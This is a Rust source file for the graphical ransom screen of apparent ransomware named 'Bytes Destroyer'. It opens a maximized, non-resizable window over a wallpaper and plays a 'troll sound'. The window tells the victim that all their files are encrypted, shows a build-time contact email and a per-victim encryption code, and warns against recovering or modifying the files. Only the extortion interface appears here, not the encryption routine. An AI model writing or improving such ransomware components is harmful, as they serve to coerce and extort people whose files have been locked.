// src/gui/mod.rs
use crate::gui::radio::play_troll_sound;
use eframe::egui;
use egui::{Color32, CornerRadius, Margin, Stroke, Visuals};

const PROGRAM_NAME: &str = match option_env!("NAME") {
    Some(v) => v,
    None => "Bytes Destroyer",
};
const CONTACT_EMAIL: &str = match option_env!("EMAIL") {
    Some(v) => v,
    None => "example@example.com",
};

fn wallpaper_bytes() -> &'static [u8] {
    include_bytes!("../../assets/wallpaper.png")
}

fn wallpaper_dimensions() -> (u32, u32) {
    let (w, h) = image::ImageReader::new(std::io::Cursor::new(wallpaper_bytes()))
        .with_guessed_format()
        .ok()
        .and_then(|r| r.into_dimensions().ok())
        .unwrap_or((900, 600));
    if w == 0 || h == 0 { (900, 600) } else { (w, h) }
}

/// Derive every color in the UI from one base color.
/// `scale` multiplies each RGB channel (0.0–1.0), and `alpha` sets opacity.
fn shade(base: Color32, scale: f32, alpha: u8) -> Color32 {
    let [r, g, b, _] = base.to_array();
    Color32::from_rgba_unmultiplied(
        ((r as f32 * scale).clamp(0.0, 255.0)) as u8,
        ((g as f32 * scale).clamp(0.0, 255.0)) as u8,
        ((b as f32 * scale).clamp(0.0, 255.0)) as u8,
        alpha,
    )
}

pub struct GUI_window {
    title: String,
    email: String,
    code: String,
    base_color: Color32,
}

impl GUI_window {
    /// `base_color` drives the whole palette. Pass red for a red theme,
    /// green for a green theme, purple for purple, etc.
    pub fn new(code: String, base_color: Color32) -> GUI_window {
        GUI_window {
            title: PROGRAM_NAME.to_string(),
            email: CONTACT_EMAIL.to_string(),
            code,
            base_color,
        }
    }

    pub fn play_music(&self) -> &Self {
        play_troll_sound();
        self
    }

    pub fn build_gui(&self) -> &Self {
        let title = self.title.clone();
        let email = self.email.clone();
        let code = self.code.clone();
        let base_color = self.base_color;

        let options = eframe::NativeOptions {
            viewport: egui::ViewportBuilder::default()
                .with_title(&title)
                .with_resizable(false)
                .with_maximized(true)
                .with_visible(true),
            ..Default::default()
        };

        if let Err(e) = eframe::run_native(
            &title.clone(),
            options,
            Box::new(move |cc| {
                egui_extras::install_image_loaders(&cc.egui_ctx);
                apply_theme(&cc.egui_ctx, base_color);
                Ok(Box::new(GuiApp { title, email, code, base_color }))
            }),
        ) {
            eprintln!("[gui] eframe failed: {e}");
        }

        self
    }
}

/// Every slot in `Visuals` is derived from `base` — no hardcoded red.
fn apply_theme(ctx: &egui::Context, base: Color32) {
    let mut visuals = Visuals::dark();

    // Background: very dark shade of the base color (0.06–0.10 of the hue).
    visuals.panel_fill = shade(base, 0.06, 255);
    visuals.window_fill = shade(base, 0.09, 255);
    visuals.extreme_bg_color = shade(base, 0.03, 255);

    // Body text: light tint of the base hue, not pure white.
    visuals.override_text_color = Some(shade(base, 1.0, 230));

    // Widget strokes scale with the base color.
    visuals.widgets.noninteractive.bg_stroke =
        Stroke::new(1.0, shade(base, 0.20, 255));
    visuals.widgets.noninteractive.fg_stroke =
        Stroke::new(1.0, shade(base, 0.60, 255));
    visuals.widgets.inactive.fg_stroke =
        Stroke::new(1.0, shade(base, 0.80, 255));
    visuals.widgets.hovered.fg_stroke =
        Stroke::new(1.5, shade(base, 1.0, 255));
    visuals.widgets.active.fg_stroke =
        Stroke::new(1.5, shade(base, 1.0, 255));

    // Selection: deep tint of the base, full accent stroke.
    visuals.selection.bg_fill = shade(base, 0.45, 255);
    visuals.selection.stroke = Stroke::new(1.0, shade(base, 1.0, 255));

    ctx.set_visuals(visuals);
}

struct GuiApp {
    title: String,
    email: String,
    code: String,
    base_color: Color32,
}

impl eframe::App for GuiApp {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        // --- Wallpaper: full window, 50% opacity ---
        let rect = ui.max_rect();
        egui::Image::from_bytes("bytes://wallpaper.png", wallpaper_bytes().to_vec())
            .tint(Color32::from_white_alpha(128))
            .fit_to_exact_size(rect.size())
            .paint_at(ui, rect);

        let base = self.base_color;
        let accent = shade(base, 1.0, 255);
        let muted = shade(base, 0.55, 200);
        let body_text = shade(base, 0.95, 235);
        let data_text = shade(base, 1.0, 245);
        let card_border = shade(base, 0.25, 255);
        let card_fill = Color32::from_black_alpha(200);
        let data_fill = Color32::from_black_alpha(140);
        let data_border = shade(base, 0.30, 255);

        // --- Content: perfectly centered card (X and Y) ---
        egui::CentralPanel::default()
            .frame(egui::Frame::NONE)
            .show_inside(ui, |ui| {
                // Full remaining area of the window.
                let full = ui.available_rect_before_wrap();

                // Fixed card size — adjust as needed.
                let card_width = 540.0;
                let card_height = 460.0;

                // Compute top-left so the card sits at the exact center.
                let x = full.center().x - card_width / 2.0;
                let y = full.center().y - card_height / 2.0;

                // Place the card at that position.
                ui.allocate_new_ui(
                    egui::UiBuilder::new().max_rect(egui::Rect::from_min_size(
                        egui::pos2(x, y),
                        egui::vec2(card_width, card_height),
                    )),
                    |ui| {
                        egui::Frame::default()
                            .fill(card_fill)
                            .stroke(Stroke::new(1.0, card_border))
                            .corner_radius(CornerRadius::same(16))
                            .inner_margin(Margin::symmetric(36, 32))
                            .show(ui, |ui| {
                                ui.set_width(card_width - 72.0); // minus inner margin
                                ui.vertical_centered(|ui| {
                                    // Warning icon
                                    ui.label(
                                        egui::RichText::new("⚠")
                                            .size(56.0)
                                            .color(accent),
                                    );
                                    ui.add_space(8.0);

                                    // Title
                                    ui.label(
                                        egui::RichText::new(&self.title)
                                            .size(34.0)
                                            .color(accent)
                                            .strong(),
                                    );
                                    ui.add_space(6.0);

                                    // Subtitle
                                    ui.label(
                                        egui::RichText::new(
                                            "All of your files have been encrypted",
                                        )
                                        .size(16.0)
                                        .color(body_text),
                                    );

                                    ui.add_space(28.0);

                                    // Contact section
                                    section_header(
                                        ui,
                                        "To unlock them, contact me with your encryption code",
                                        muted,
                                    );
                                    egui::Frame::default()
                                        .fill(data_fill)
                                        .stroke(Stroke::new(1.0, data_border))
                                        .corner_radius(CornerRadius::same(8))
                                        .inner_margin(Margin::symmetric(20, 14))
                                        .show(ui, |ui| {
                                            ui.add(
                                                egui::Label::new(
                                                    egui::RichText::new(&self.email)
                                                        .size(18.0)
                                                        .color(data_text)
                                                        .monospace(),
                                                )
                                                .selectable(true),
                                            );
                                        });

                                    ui.add_space(24.0);

                                    // Decryption code section
                                    section_header(
                                        ui,
                                        "Your encryption code is",
                                        muted,
                                    );
                                    egui::Frame::default()
                                        .fill(data_fill)
                                        .stroke(Stroke::new(1.0, data_border))
                                        .corner_radius(CornerRadius::same(8))
                                        .inner_margin(Margin::symmetric(20, 14))
                                        .show(ui, |ui| {
                                            ui.add(
                                                egui::Label::new(
                                                    egui::RichText::new(&self.code)
                                                        .size(20.0)
                                                        .color(accent)
                                                        .monospace()
                                                        .strong(),
                                                )
                                                .selectable(true),
                                            );
                                        });

                                    ui.add_space(28.0);

                                    // Footer warnings
                                    ui.label(
                                        egui::RichText::new(
                                            "Do not attempt to recover the files yourself.",
                                        )
                                        .size(13.0)
                                        .color(muted)
                                        .italics(),
                                    );
                                    ui.add_space(6.0);
                                    ui.label(
                                        egui::RichText::new(
                                            "Modifying encrypted files may make recovery impossible.",
                                        )
                                        .size(13.0)
                                        .color(muted)
                                        .italics(),
                                    );
                                });
                            });
                    },
                );
            });
    }
}

fn section_header(ui: &mut egui::Ui, text: &str, color: Color32) {
    ui.label(
        egui::RichText::new(text)
            .size(11.0)
            .color(color)
            .strong(),
    );
    ui.add_space(4.0);
}